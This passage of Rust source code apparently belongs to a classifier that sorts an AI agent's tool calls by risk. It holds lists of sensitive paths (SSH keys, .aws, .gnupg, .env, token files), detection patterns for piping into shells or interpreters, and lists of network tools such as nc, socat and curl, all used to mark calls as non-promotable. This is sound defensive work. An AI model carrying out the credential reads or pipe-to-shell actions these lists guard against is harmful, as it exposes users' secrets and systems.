                for el in extract_json_array_elements(t, 32) {
                    let et = el.trim();
                    if et.starts_with('{') {
                        let ef = extract_top_level_fields(
                            et,
                            &["path", "Path", "file_path", "TargetFile", "target_file"],
                        );
                        for k in ["path", "Path", "file_path", "TargetFile", "target_file"] {
                            if let Some(v) = ef.get(k) {
                                if !v.is_empty() {
                                    paths.push(v.clone());
                                }
                            }
                        }
                    } else if !et.is_empty() {
                        paths.push(et.to_string());
                    }
                }
            }
        }
    }
    paths
}

/// Return true when a call accesses a guard/hook/systemd/confinement file in a way that
/// must ALWAYS remain non-promotable and AMBER (never GREEN) in shadow observations,
/// matching Python `lane_promoter.classify_non_promotable_amber_reason` for guard files.
pub(crate) fn is_guard_file_non_promotable_rs(
    tool_name: &str,
    args: &HashMap<String, String>,
    payload: &HashMap<String, String>,
    cmds: &[String],
) -> bool {
    let paths = extract_security_paths_rs(args, payload, cmds);
    if XP_READONLY_GUARD_TOOLS.contains(&tool_name) && cmds.is_empty() {
        return paths.iter().any(|p| matches_guard_file_rs(p));
    }
    if !cmds.is_empty() {
        return cmds.iter().any(|c| matches_guard_file_rs(c))
            || paths.iter().any(|p| matches_guard_file_rs(p));
    }
    false
}

#[derive(Debug, Clone)]
pub(crate) struct XpSkeleton {
    pub pattern_hash: String,
    pub tool_name: String,
    pub exec_basename: String,
    pub flag_shape: String,
    pub scope_root_class: String,
    pub mutates_disk: bool,
    pub touches_network: bool,
    pub payload_bucket: String,
    pub non_promotable: bool,
    #[allow(dead_code)]
    pub target_path: String,
    pub preview: String,
}

fn py_basename(s: &str) -> &str {
    s.rsplit('/').next().unwrap_or(s)
}

fn py_splitext_ext(p: &str) -> String {
    let base = py_basename(p);
    let trimmed = base.trim_start_matches('.');
    if let Some((_, ext)) = trimmed.rsplit_once('.') {
        ext.to_ascii_lowercase()
    } else {
        String::new()
    }
}

fn json_escape_ascii(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    for ch in s.chars() {
        match ch {
            '"' => out.push_str("\\\""),
            '\\' => out.push_str("\\\\"),
            '\x08' => out.push_str("\\b"),
            '\x0c' => out.push_str("\\f"),
            '\n' => out.push_str("\\n"),
            '\r' => out.push_str("\\r"),
            '\t' => out.push_str("\\t"),
            c if (c as u32) < 0x20 => {
                let _ = write!(out, "\\u{:04x}", c as u32);
            }
            c if c.is_ascii() => out.push(c),
            c => {
                let code = c as u32;
                if code <= 0xFFFF {
                    let _ = write!(out, "\\u{:04x}", code);
                } else {
                    let v = code - 0x10000;
                    let hi = 0xD800 + (v >> 10);
                    let lo = 0xDC00 + (v & 0x3FF);
                    let _ = write!(out, "\\u{:04x}\\u{:04x}", hi, lo);
                }
            }
        }
    }
    out
}

fn shlex_split_safe_rs(cmd: &str) -> Vec<String> {
    if let Some(toks) = posix_shlex_split(cmd) {
        return toks;
    }
    cmd.split_whitespace().map(|s| s.to_string()).collect()
}

const SENSITIVE_PATH_FRAGMENTS: &[&str] = &[
    ".ssh",
    "id_ed25519",
    "id_rsa",
    "id_ecdsa",
    ".aws",
    ".gnupg",
    "/etc/",
    "/usr/",
    "/root/",
    "/boot/",
    "/sys/",
];

const SENSITIVE_SCOPE_MARKERS: &[&str] = &[
    "/.ssh",
    "~/.ssh",
    ".ssh/",
    "id_ed25519",
    "id_rsa",
    "id_ecdsa",
    "/.aws",
    "~/.aws",
    ".aws/",
    "/.gnupg",
    "~/.gnupg",
    ".gnupg/",
    "/etc/",
    "/usr/",
    "/root/",
    "/boot/",
    "/sys/",
];

const SAFE_ENV_SUFFIXES_RS: &[&str] = &["example", "sample", "template", "dist", "schema"];

const SENSITIVE_EXACT_FILENAMES_RS: &[&str] = &[
    ".netrc",
    ".npmrc",
    ".pypirc",
    "credentials",
    "secrets",
    "oauth_token",
    "auth_token",
    "access_token",
    "refresh_token",
];

const SENSITIVE_FILE_EXTS_RS: &[&str] = &[
    ".pem",
    ".key",
    ".p12",
    ".pfx",
    ".jks",
    ".secret",
    ".secrets",
    ".cred",
    ".creds",
];

const SENSITIVE_CONFIG_EXTS_RS: &[&str] = &[
    "json", "yaml", "yml", "toml", "ini", "txt", "conf", "cfg", "db", "sqlite",
];

const SENSITIVE_STEM_EXACT_RS: &[&str] = &["token", "tokens", "creds"];

const SENSITIVE_STEM_MARKERS_RS: &[&str] = &[
    "oauth",
    "credential",
    "secret",
    "passwd",
    "password",
    "private_key",
    "privkey",
    "api_key",
    "apikey",
    "auth_token",
    "access_token",
    "refresh_token",
    "id_token",
    "bearer_token",
];

fn is_sensitive_filename_rs(p_norm: &str) -> bool {
    let trimmed = p_norm.trim_end_matches('/');
    let base = trimmed.rsplit('/').next().unwrap_or("").to_ascii_lowercase();
    if base.is_empty() {
        return false;
    }
    if base == ".env" {
        return true;
    }
    if base.starts_with(".env.") {
        let suffix = base.rsplit('.').next().unwrap_or("");
        return !SAFE_ENV_SUFFIXES_RS.contains(&suffix);
    }
    if SENSITIVE_EXACT_FILENAMES_RS.contains(&base.as_str()) {
        return true;
    }
    if SENSITIVE_FILE_EXTS_RS.iter().any(|e| base.ends_with(e)) {
        return true;
    }
    if let Some((stem, ext)) = base.rsplit_once('.') {
        if SENSITIVE_CONFIG_EXTS_RS.contains(&ext)
            && (SENSITIVE_STEM_EXACT_RS.contains(&stem)
                || SENSITIVE_STEM_MARKERS_RS.iter().any(|m| stem.contains(m)))
        {
            return true;
        }
    }
    false
}

fn normalize_home_prefix_rs(p: &str) -> String {
    if p == "~" || p.starts_with("~/") || p.starts_with("$HOME/") || p.starts_with("${HOME}/") {
        let home_dir = env::var("HOME")
            .ok()
            .filter(|s| !s.is_empty() && s != "~")
            .unwrap_or_else(|| "/home/user".to_string());
        let h = home_dir.trim_end_matches('/');
        if p == "~" {
            return h.to_string();
        }
        if let Some(rest) = p.strip_prefix("~/") {
            return format!("{}/{}", h, rest);
        }
        if let Some(rest) = p.strip_prefix("$HOME/") {
            return format!("{}/{}", h, rest);
        }
        if let Some(rest) = p.strip_prefix("${HOME}/") {
            return format!("{}/{}", h, rest);
        }
    }
    p.to_string()
}

fn is_scope_promotable_rs(scope_root_class: &str, mutates_disk: bool) -> bool {
    let safe_read = matches!(
        scope_root_class,
        "repo_workspace"
            | "shared_workspace"
            | "shared_drafts"
            | "shared_board"
            | "agy_scratch"
            | "tmp_scratch"
            | "lakshmi_state"
            | "whitemagic_state"
            | "antigravity_artifacts"
            | "user_docs"
            | "local_bin"
            | "control_plane"
            | "mcp_tool"
    );
    let safe_write = matches!(
        scope_root_class,
        "repo_workspace"
            | "shared_workspace"
            | "shared_drafts"
            | "shared_board"
            | "agy_scratch"
            | "tmp_scratch"
    );
    safe_read && (!mutates_disk || safe_write)
}

fn extract_all_paths_from_cmd_rs(cmd: &str) -> Vec<String> {
    let raw_toks = shlex_split_safe_rs(cmd.trim());
    let (idx, _) = strip_cmd_wrappers_rs(&raw_toks);
    let mut out: Vec<String> = Vec::new();
    if idx < raw_toks.len() {
        let arg_toks = &raw_toks[idx + 1..];
        for tok in arg_toks {
            let cleaned = tok.trim_matches(|c| matches!(c, '\'' | '"' | ',' | ';'));
            if cleaned.is_empty() {
                continue;
            }
            let low = cleaned.to_ascii_lowercase();
            if SENSITIVE_PATH_FRAGMENTS.iter().any(|frag| low.contains(frag))
                || (cleaned.starts_with('/') && cleaned.len() > 2)
                || cleaned.starts_with("~/")
                || cleaned.starts_with("$HOME/")
                || cleaned.starts_with("${HOME}/")
            {
                out.push(cleaned.to_string());
            }
        }
        let head = raw_toks[idx].trim_matches(|c| matches!(c, '\'' | '"' | ',' | ';'));
        if (head.starts_with('/')
            && head.len() > 2
            && !["/bin/", "/usr/bin/", "/usr/local/bin/", "/sbin/", "/usr/sbin/"]
                .iter()
                .any(|pfx| head.starts_with(pfx)))
            || head.starts_with("~/")
            || head.starts_with("$HOME/")
            || head.starts_with("${HOME}/")
        {
            out.push(head.to_string());
        }
    }
    out
}

fn scope_risk_rank_rs(scope: &str) -> u8 {
    match scope {
        "system_or_external" => 0,
        "gemini_config" => 1,
        "workspace_or_other" => 2,
        "lakshmi_state" | "whitemagic_state" | "antigravity_artifacts" | "user_docs"
        | "local_bin" => 3,
        "mcp_tool" | "control_plane" => 4,
        "repo_workspace" | "shared_workspace" | "shared_drafts" | "shared_board"
        | "agy_scratch" | "tmp_scratch" => 5,
        _ => 2,
    }
}

fn strictest_scope_root_rs(paths: &[String], cwd: &str, tool_name: &str) -> (&'static str, String) {
    if paths.is_empty() {
        return (classify_scope_root_rs(cwd, cwd, tool_name), cwd.to_string());
    }
    let mut best_scope: &'static str = "workspace_or_other";
    let mut best_path = String::new();
    let mut best_rank: u8 = u8::MAX;
    for raw_p in paths {
        let resolved = if !raw_p.is_empty() && !cwd.is_empty() && !raw_p.starts_with('/') {
            posix_normpath(&format!("{}/{}", cwd.trim_end_matches('/'), raw_p))
        } else if raw_p.is_empty() {
            cwd.to_string()
        } else {
            raw_p.clone()
        };
        let sc = classify_scope_root_rs(&resolved, cwd, tool_name);
        let rank = scope_risk_rank_rs(sc);
        if rank < best_rank {
            best_rank = rank;
            best_scope = sc;
            best_path = resolved;
        }
    }
    (best_scope, best_path)
}

fn is_safe_plugin_doc_rs(p_norm: &str) -> bool {
    if !p_norm.contains(".gemini/config/plugins/") {
        return false;
    }
    let low = p_norm.to_ascii_lowercase();
    if low.contains("/hooks/")
        || low.ends_with("/hooks.json")
        || low.ends_with("/settings.json")
        || low.ends_with("/mcp_config.json")
    {
        return false;
    }
    p_norm.contains("/skills/")
        || p_norm.contains("/rules/")
        || p_norm.ends_with("/.claude-plugin/plugin.json")
        || p_norm.ends_with("/plugin.json")
}

fn classify_scope_root_rs(target_path: &str, cwd: &str, tool_name: &str) -> &'static str {
    let p = if !target_path.is_empty() { target_path } else { cwd };
    if !p.is_empty() {
        let low_raw = p.to_ascii_lowercase();
        if SENSITIVE_SCOPE_MARKERS.iter().any(|seg| low_raw.contains(seg)) {
            return "system_or_external";
        }
        let p_norm = normalize_home_prefix_rs(p);
        let low_norm = p_norm.to_ascii_lowercase();
        if SENSITIVE_SCOPE_MARKERS.iter().any(|seg| low_norm.contains(seg)) {
            return "system_or_external";
        }
        if is_sensitive_filename_rs(&p_norm) {
            return "system_or_external";
        }
        if p_norm.contains(".local/share/lakshmi") {
            return "lakshmi_state";
        }
        if p_norm.contains(".local/share/whitemagic") {
            return "whitemagic_state";
        }
        if p_norm.contains("SharedWorkspace/drafts") {
            return "shared_drafts";
        }
        if p_norm.contains("SharedWorkspace/board") {
            return "shared_board";
        }
        if p_norm.contains("SharedWorkspace") {
            return "shared_workspace";
        }
        if (p_norm.contains("antigravity/brain/") && p_norm.contains("/scratch"))
            || p_norm.contains(".gemini/antigravity/scratch")
        {
            return "agy_scratch";
        }
        if p_norm.contains(".gemini/antigravity/mcp/")
            || p_norm.contains(".gemini/antigravity/brain/")
            || p_norm.contains(".gemini/antigravity/builtin/skills/")
            || p_norm.contains(".gemini/config/skills/")
            || is_safe_plugin_doc_rs(&p_norm)
        {
            return "antigravity_artifacts";
        }
        if p_norm.contains(".gemini/config") || p_norm.contains(".gemini/antigravity") || p_norm.contains("/.gemini/") {
            return "gemini_config";
        }
        if p_norm.contains("/repos/") || p_norm.contains("Desktop/front burner/repos") {
            return "repo_workspace";
        }
        if p_norm.contains("Desktop/docs/")
            || p_norm.contains("Desktop/WhiteMagic")
            || p_norm.contains("Desktop/front burner/")
        {
            return "user_docs";
        }
        if p_norm.contains("/.local/bin/") {
            return "local_bin";
        }
        if p_norm.starts_with("/tmp") || p_norm.starts_with("/var/tmp") {
            return "tmp_scratch";
        }
        if !p_norm.starts_with('/') && !cwd.is_empty() {
            return classify_scope_root_rs(cwd, "", tool_name);
        }
    }
    if XP_CONTROL_PLANE_TOOLS.contains(&tool_name) {
        return "control_plane";
    }
    if tool_name == "call_mcp_tool" || tool_name.starts_with("mcp_") {
        return "mcp_tool";
    }
    "workspace_or_other"
}

fn extract_target_paths_rs(
    args: &HashMap<String, String>,
    payload: &HashMap<String, String>,
    cmds: &[String],
) -> Vec<String> {
    let mut paths: Vec<String> = Vec::new();
    for k in ["Path", "path", "TargetFile", "file_path", "target_file", "DirectoryPath"] {
        if let Some(v) = args.get(k) {
            if !v.is_empty() {
                paths.push(v.clone());
            }
        }
    }
    for lk in ["edits", "ReplacementChunks"] {
        if let Some(raw) = args.get(lk) {
            let t = raw.trim();
            if t.starts_with('[') {
                for el in extract_json_array_elements(t, 32) {
                    if el.trim_start().starts_with('{') {
                        let ef = extract_top_level_fields(&el, &["path", "Path", "file_path", "TargetFile", "target_file"]);
                        for k in ["path", "Path", "file_path", "TargetFile", "target_file"] {
                            if let Some(v) = ef.get(k) {
                                if !v.is_empty() {
                                    paths.push(v.clone());
                                }
                            }
                        }
                    }
                }
            }
        }
    }
    for cmd in cmds {
        paths.extend(extract_all_paths_from_cmd_rs(cmd));
    }
    if paths.is_empty() {
        if let Some(cwd) = args
            .get("cwd")
            .filter(|s| !s.is_empty())
            .or_else(|| args.get("Cwd").filter(|s| !s.is_empty()))
            .or_else(|| payload.get("cwd").filter(|s| !s.is_empty()))
        {
            paths.push(cwd.clone());
        }
    }
    paths
}

fn has_real_output_redirect_rs(first_line: &str) -> bool {
    if !first_line.contains('>') {
        return false;
    }
    let mut out = String::with_capacity(first_line.len());
    let mut in_sq = false;
    let mut in_dq = false;
    let mut escaped = false;
    for ch in first_line.chars() {
        if escaped {
            escaped = false;
            out.push(' ');
            continue;
        }
        if ch == '\\' && !in_sq {
            escaped = true;
            out.push(' ');
            continue;
        }
        if ch == '\'' && !in_dq {
            in_sq = !in_sq;
            out.push(' ');
            continue;
        }
        if ch == '"' && !in_sq {
            in_dq = !in_dq;
            out.push(' ');
            continue;
        }
        out.push(if in_sq || in_dq { ' ' } else { ch });
    }
    let mut cleaned = out;
    for pat in [
        "&>/dev/null",
        "2>/dev/null",
        "1>/dev/null",
        ">/dev/null",
        "2>&1",
        "1>&2",
        ">&2",
        ">&1",
    ] {
        cleaned = cleaned.replace(pat, " ");
    }
    cleaned.contains('>')
}

fn is_env_assignment_rs(tok: &str) -> bool {
    let Some((name, _)) = tok.split_once('=') else {
        return false;
    };
    let mut chars = name.chars();
    let Some(c0) = chars.next() else {
        return false;
    };
    if !(c0.is_ascii_alphabetic() || c0 == '_') {
        return false;
    }
    chars.all(|ch| ch.is_ascii_alphanumeric() || ch == '_')
}

pub(crate) fn strip_cmd_wrappers_rs(raw_toks: &[String]) -> (usize, bool) {
    let n = raw_toks.len();
    let mut idx = 0usize;
    let mut wrapper_non_promotable = false;

    while idx < n {
        let tok = raw_toks[idx].as_str();
        if is_env_assignment_rs(tok) {
            if tok.contains("$(") || tok.contains('`') {
                wrapper_non_promotable = true;
            }
            idx += 1;
            continue;
        }
        match py_basename(tok) {
            "env" => {
                idx += 1;
                while idx < n {
                    let t = raw_toks[idx].as_str();
                    if t == "--" {
                        idx += 1;
                        break;
                    } else if matches!(
                        t,
                        "-i" | "-0" | "--ignore-environment" | "--null" | "-v" | "--debug"
                    ) || t.starts_with("--unset=")
                        || t.starts_with("--chdir=")
                        || t.starts_with("--default-signal")
                        || t.starts_with("--ignore-signal")
                        || t.starts_with("--block-signal")
                    {
                        idx += 1;
                    } else if matches!(t, "-u" | "-C" | "-P" | "--unset" | "--chdir") {
                        idx += if idx + 1 < n { 2 } else { 1 };
                    } else if (t.starts_with("-u") || t.starts_with("-C") || t.starts_with("-P"))
                        && t.len() > 2
                    {
                        idx += 1;
                    } else if matches!(t, "-S" | "--split-string") {
                        wrapper_non_promotable = true;
                        idx += if idx + 1 < n { 2 } else { 1 };
                    } else if (t.starts_with("-S") && t.len() > 2)
                        || t.starts_with("--split-string=")
                    {
                        wrapper_non_promotable = true;
                        idx += 1;
                    } else if t.starts_with('-') {
                        wrapper_non_promotable = true;
                        idx += 1;
                    } else {
                        break;
                    }
                }
            }
            "nice" => {
                idx += 1;
                while idx < n {
                    let t = raw_toks[idx].as_str();
                    if t == "--" {
                        idx += 1;
                        break;
                    } else if matches!(t, "-n" | "--adjustment") {
                        idx += if idx + 1 < n { 2 } else { 1 };
                    } else if (t.starts_with("-n") && t.len() > 2)
                        || t.starts_with("--adjustment=")
                    {
                        idx += 1;
                    } else if let Some(rest) = t.strip_prefix('-') {
                        let digits = rest.strip_prefix('+').unwrap_or(rest);
                        if !digits.is_empty() && digits.chars().all(|c| c.is_ascii_digit()) {
                            idx += 1;
                        } else {
                            break;
                        }
                    } else {
                        break;
                    }
                }
            }
            "command" => {
                let mut peek = idx + 1;
                let mut is_query = false;
                while peek < n {
                    let t = raw_toks[peek].as_str();
                    if t == "--" || !t.starts_with('-') {
                        break;
                    }
                    if t == "-v"
                        || t == "-V"
                        || (!t.starts_with("--") && (t.contains('v') || t.contains('V')))
                    {
                        is_query = true;
                        break;
                    }
                    peek += 1;
                }
                if is_query {
                    break;
                }
                idx += 1;
                while idx < n {
                    match raw_toks[idx].as_str() {
                        "--" => {
                            idx += 1;
                            break;
                        }
                        "-p" => {
                            idx += 1;
                        }
                        _ => break,
                    }
                }
            }
            "nohup" => {
                idx += 1;
                if idx < n && raw_toks[idx] == "--" {
                    idx += 1;
                }
            }
            "timeout" => {
                idx += 1;
                while idx < n {
                    let t = raw_toks[idx].as_str();
                    if t == "--" {
                        idx += 1;
                        break;
                    } else if matches!(
                        t,
                        "-v" | "--verbose" | "--foreground" | "--preserve-status"
                    ) || t.starts_with("--kill-after=")
                        || t.starts_with("--signal=")
                    {
                        idx += 1;
                    } else if matches!(t, "-k" | "-s" | "--kill-after" | "--signal") {
                        idx += if idx + 1 < n { 2 } else { 1 };
                    } else if (t.starts_with("-k") || t.starts_with("-s")) && t.len() > 2 {
                        idx += 1;
                    } else {
                        break;
                    }
                }
                if idx < n {
                    idx += 1;
                }
            }
            "stdbuf" => {
                idx += 1;
                while idx < n {
                    let t = raw_toks[idx].as_str();
                    if t == "--" {
                        idx += 1;
                        break;
                    } else if matches!(t, "-i" | "-o" | "-e") {
                        idx += if idx + 1 < n { 2 } else { 1 };
                    } else if t.starts_with("-i")
                        || t.starts_with("-o")
                        || t.starts_with("-e")
                        || t.starts_with("--input=")
                        || t.starts_with("--output=")
                        || t.starts_with("--error=")
                    {
                        idx += 1;
                    } else {
                        break;
                    }
                }
            }
            "time" => {
                idx += 1;
                while idx < n {
                    let t = raw_toks[idx].as_str();
                    if t == "--" {
                        idx += 1;
                        break;
                    } else if matches!(
                        t,
                        "-p" | "-v" | "-q" | "--portability" | "--verbose" | "--quiet"
                    ) || t.starts_with("--format=")
                        || t.starts_with("--output=")
                    {
                        idx += 1;
                    } else if matches!(t, "-f" | "-o") {
                        idx += if idx + 1 < n { 2 } else { 1 };
                    } else if (t.starts_with("-f") || t.starts_with("-o")) && t.len() > 2 {
                        idx += 1;
                    } else {
                        break;
                    }
                }
            }
            "ionice" => {
                idx += 1;
                while idx < n {
                    let t = raw_toks[idx].as_str();
                    if t == "--" {
                        idx += 1;
                        break;
                    } else if matches!(t, "-t" | "--ignore")
                        || t.starts_with("--class=")
                        || t.starts_with("--classdata=")
                    {
                        idx += 1;
                    } else if matches!(t, "-c" | "-n") {
                        idx += if idx + 1 < n { 2 } else { 1 };
                    } else if (t.starts_with("-c") || t.starts_with("-n")) && t.len() > 2 {
                        idx += 1;
                    } else {
                        break;
                    }
                }
            }
            "setsid" => {
                idx += 1;
                while idx < n {
                    let t = raw_toks[idx].as_str();
                    if t == "--" {
                        idx += 1;
                        break;
                    } else if matches!(t, "-c" | "-f" | "-w" | "--ctty" | "--fork" | "--wait") {
                        idx += 1;
                    } else {
                        break;
                    }
                }
            }
            "taskset" => {
                idx += 1;
                let mut saw_c = false;
                while idx < n {
                    let t = raw_toks[idx].as_str();
                    if t == "--" {
                        idx += 1;
                        break;
                    } else if matches!(t, "-p" | "--pid" | "--cpu-list") {
                        idx += 1;
                    } else if t == "-c" {
                        saw_c = true;
                        idx += if idx + 1 < n { 2 } else { 1 };
                    } else if t.starts_with("-c") && t.len() > 2 {
                        saw_c = true;
                        idx += 1;
                    } else {
                        break;
                    }
                }
                if !saw_c && idx + 1 < n && !raw_toks[idx].starts_with('-') {
                    idx += 1;
                }
            }
            "exec" => {
                wrapper_non_promotable = true;
                idx += 1;
                while idx < n {
                    let t = raw_toks[idx].as_str();
                    if t == "--" {
                        idx += 1;
                        break;
                    } else if matches!(t, "-c" | "-l") {
                        idx += 1;
                    } else if t == "-a" {
                        idx += if idx + 1 < n { 2 } else { 1 };
                    } else if t.starts_with("-a") && t.len() > 2 {
                        idx += 1;
                    } else {
                        break;
                    }
                }
            }
            _ => break,
        }
    }

    (idx, wrapper_non_promotable)
}

fn unfold_and_scan_shell_rs(cmd: &str) -> (String, bool, bool, bool) {
    let chars: Vec<char> = cmd.chars().collect();
    let n = chars.len();
    let mut unfolded = String::with_capacity(cmd.len());
    let mut outer = String::with_capacity(cmd.len());
    let mut in_sq = false;
    let mut in_dq = false;
    let mut has_unquoted_nl = false;
    let mut has_cmd_subst = false;
    let mut i = 0usize;
    while i < n {
        let ch = chars[i];
        if ch == '\\' && !in_sq {
            if i + 1 < n && chars[i + 1] == '\n' {
                unfolded.push(' ');
                outer.push(' ');
                i += 2;
                continue;
            }
            if i + 2 < n && chars[i + 1] == '\r' && chars[i + 2] == '\n' {
                unfolded.push(' ');
                outer.push(' ');
                i += 3;
                continue;
            }
            if i + 1 < n {
                unfolded.push(ch);
                unfolded.push(chars[i + 1]);
                outer.push(' ');
                outer.push(' ');
                i += 2;
                continue;
            }
        }
        if ch == '\'' && !in_dq {
            in_sq = !in_sq;
            unfolded.push(ch);
            outer.push(' ');
            i += 1;
            continue;
        }
        if ch == '"' && !in_sq {
            in_dq = !in_dq;
            unfolded.push(ch);
            outer.push(' ');
            i += 1;
            continue;
        }
        unfolded.push(ch);
        if !in_sq && (ch == '`' || (ch == '$' && i + 1 < n && chars[i + 1] == '(')) {
            has_cmd_subst = true;
        }
        if in_sq || in_dq {
            outer.push(' ');
        } else {
            if ch == '\n' {
                has_unquoted_nl = true;
            }
            outer.push(ch);
        }
        i += 1;
    }
    let mut outer_cleaned = outer;
    for pat in [
        "&>/dev/null",
        "2>/dev/null",
        "1>/dev/null",
        ">/dev/null",
        "2>&1",
        "1>&2",
        ">&2",
        ">&1",
    ] {
        outer_cleaned = outer_cleaned.replace(pat, " ");
    }
    let has_chain_op = outer_cleaned.contains("&&")
        || outer_cleaned.contains("||")
        || outer_cleaned.contains(';')
        || outer_cleaned.contains('|')
        || outer_cleaned.contains('&');
    (unfolded, has_unquoted_nl, has_cmd_subst, has_chain_op)
}

pub(crate) fn canonical_skeleton_rs(
    tool_name: &str,
    args: &HashMap<String, String>,
    all_arg_keys: &[String],
    payload: &HashMap<String, String>,
    cmds: &[String],
) -> XpSkeleton {
    let mut exec_basename = String::new();
    let flag_shape: String;
    let mut non_promotable = false;
    let mut cmd_mutates = false;
    let mut cmd_network = false;

    if let Some(cmd0_raw) = cmds.first() {
        let cmd0 = cmd0_raw.trim();
        let (cmd0_unfolded, has_unquoted_nl, has_cmd_subst, has_chain_op) =
            unfold_and_scan_shell_rs(cmd0);
        let first_line = cmd0_unfolded.split('\n').next().unwrap_or("");
        if has_unquoted_nl || has_cmd_subst || has_chain_op {
            non_promotable = true;
        }
        let lower0 = cmd0_unfolded.to_ascii_lowercase();
        if [
            "| sh", "| bash", "| zsh", "| python", "| python3", "| node", "| perl", "| ruby",
            "|sh", "|bash", "|zsh", "|python", "|python3", "|node", "|perl", "|ruby",
        ]
        .iter()
        .any(|tok| lower0.contains(tok))
        {
            non_promotable = true;
        }
        let raw_toks = shlex_split_safe_rs(first_line);
        let (idx, wrapper_np) = strip_cmd_wrappers_rs(&raw_toks);
        if wrapper_np {
            non_promotable = true;
        }
        let rest: &[String] = if idx < raw_toks.len() {
            exec_basename = py_basename(&raw_toks[idx]).to_string();
            &raw_toks[idx + 1..]
        } else {
            &[]
        };
        if exec_basename.starts_with('-') || exec_basename.is_empty() {
            non_promotable = true;
        }

        let mut subcmd = String::new();
        let mut py_module = String::new();
        let mut prev_was_m = false;
        let mut flags: Vec<String> = Vec::new();
        let subcmd_bins = [
            "git", "cargo", "docker", "jj", "npm", "pip", "pip3", "systemctl", "wm", "agy",
        ];
        for tok in rest {
            if matches!(tok.as_str(), "&&" | "||" | ";" | "|" | "<<" | "<<<") || tok.starts_with("<<") {
                break;
            }
            if tok.starts_with('-') {
                let flag = tok.split_once('=').map(|(f, _)| f).unwrap_or(tok.as_str());
                flags.push(flag.to_string());
                prev_was_m = flag == "-m";
            } else {
                if prev_was_m
                    && py_module.is_empty()
                    && matches!(exec_basename.as_str(), "python" | "python3")
                    && !tok.is_empty()
                    && tok.chars().all(|c| c.is_alphanumeric() || c == '-' || c == '_' || c == '.')
                    && tok.chars().any(|c| c.is_alphanumeric())
                {
                    py_module = tok.clone();
                } else if subcmd.is_empty()
                    && subcmd_bins.contains(&exec_basename.as_str())
                    && !tok.is_empty()
                    && tok.chars().all(|c| c.is_alphanumeric() || c == '-' || c == '_')
                    && tok.chars().any(|c| c.is_alphanumeric())
                {
                    subcmd = tok.clone();
                }
                prev_was_m = false;
            }
        }

        if matches!(exec_basename.as_str(), "bash" | "sh" | "zsh" | "dash" | "fish")
            && flags.iter().any(|f| matches!(f.as_str(), "-c" | "-lc" | "-ic"))
        {
            non_promotable = true;
        } else if matches!(exec_basename.as_str(), "python" | "python3" | "node" | "perl" | "ruby")
            && flags.iter().any(|f| matches!(f.as_str(), "-c" | "-e"))
        {
            non_promotable = true;
        } else if matches!(
            exec_basename.as_str(),
            "bash" | "sh" | "zsh" | "dash" | "fish" | "python" | "python3" | "node" | "perl" | "ruby"
        ) && (flags.iter().any(|f| f == "-") || first_line.contains("<<") || first_line.contains("<<<"))
        {
            non_promotable = true;
        } else if matches!(
            exec_basename.as_str(),
            "eval"
                | "sudo"
                | "su"
                | "doas"
                | "set"
                | "source"
                | "."
                | "exec"
                | "for"
                | "while"
                | "until"
                | "if"
                | "case"
                | "xargs"
                | "cd"
                | "&&"
                | "||"
                | ";"
                | "|"
                | ""
        ) {
            non_promotable = true;
        }

        if !non_promotable && !py_module.is_empty() && subcmd.is_empty() {
            subcmd = format!("m:{}", py_module);
        }

        flags.sort();
        flags.dedup();
        flags.truncate(12);
        let mut shape_parts: Vec<String> = Vec::new();
        if !subcmd.is_empty() {
            shape_parts.push(subcmd.clone());
        }
        shape_parts.extend(flags);
        flag_shape = shape_parts.join(" ");

        if matches!(
            exec_basename.as_str(),
            "rm" | "mv" | "cp" | "mkdir" | "touch" | "tee" | "sed" | "chmod" | "chown"
        ) || has_real_output_redirect_rs(first_line)
        {
            cmd_mutates = true;
        } else if exec_basename == "git"
            && matches!(
                subcmd.as_str(),
                "commit" | "checkout" | "switch" | "merge" | "rebase" | "cherry-pick" | "worktree" | "reset" | "add"
            )
        {
            cmd_mutates = true;
        }

        if matches!(
            exec_basename.as_str(),
            "curl" | "wget" | "ssh" | "scp" | "rsync" | "gh" | "nc" | "ncat" | "socat" | "telnet" | "ftp"
        ) {
            cmd_network = true;
        } else if exec_basename == "git" && matches!(subcmd.as_str(), "push" | "pull" | "fetch" | "clone") {
            cmd_network = true;
        } else if matches!(exec_basename.as_str(), "npm" | "pip" | "pip3" | "cargo")
            && matches!(subcmd.as_str(), "install" | "add" | "publish" | "update")
        {
            cmd_network = true;
        }

        if cmds.len() > 1 {
            non_promotable = true;
            for extra_raw in &cmds[1..] {
                let extra_cmd = extra_raw.trim();
                if extra_cmd.is_empty() {
                    continue;
                }
                let (extra_unfolded, _, _, _) = unfold_and_scan_shell_rs(extra_cmd);
                let extra_first_line = extra_unfolded.split('\n').next().unwrap_or("");
                let e_toks = shlex_split_safe_rs(extra_first_line);
                let (e_idx, e_wrapper_np) = strip_cmd_wrappers_rs(&e_toks);
                if e_wrapper_np {
                    non_promotable = true;
                }
                let e_base = if e_idx < e_toks.len() {
                    py_basename(&e_toks[e_idx])
                } else {
                    ""
                };
                let e_rest: &[String] = if e_idx < e_toks.len() {
                    &e_toks[e_idx + 1..]
                } else {
                    &[]
                };
                let mut e_subcmd = "";
                for etok in e_rest {
                    if matches!(etok.as_str(), "&&" | "||" | ";" | "|" | "<<" | "<<<")
                        || etok.starts_with("<<")
                    {
                        break;
                    }
                    if !etok.starts_with('-') {
                        if subcmd_bins.contains(&e_base)
                            && !etok.is_empty()
                            && etok.chars().all(|c| c.is_alphanumeric() || c == '-' || c == '_')
                            && etok.chars().any(|c| c.is_alphanumeric())
                        {
                            e_subcmd = etok.as_str();
                            break;
                        }
                    }
                }
                if matches!(
                    e_base,
                    "rm" | "mv" | "cp" | "mkdir" | "touch" | "tee" | "sed" | "chmod" | "chown"
                ) || has_real_output_redirect_rs(extra_first_line)
                {
                    cmd_mutates = true;
                } else if e_base == "git"
                    && matches!(
                        e_subcmd,
                        "commit" | "checkout" | "switch" | "merge" | "rebase" | "cherry-pick" | "worktree" | "reset" | "add"
                    )
                {
                    cmd_mutates = true;
                }
                if matches!(
                    e_base,
                    "curl" | "wget" | "ssh" | "scp" | "rsync" | "gh" | "nc" | "ncat" | "socat" | "telnet" | "ftp"
                ) {
                    cmd_network = true;
                } else if e_base == "git" && matches!(e_subcmd, "push" | "pull" | "fetch" | "clone") {
                    cmd_network = true;
                } else if matches!(e_base, "npm" | "pip" | "pip3" | "cargo")
                    && matches!(e_subcmd, "install" | "add" | "publish" | "update")
                {
                    cmd_network = true;
                }
            }
        }
    } else {
        if tool_name == "call_mcp_tool" {
            let srv = args
                .get("ServerName")
                .or_else(|| args.get("serverName"))
                .map(|s| s.trim())
                .unwrap_or("");
            let t_sub = args
                .get("ToolName")
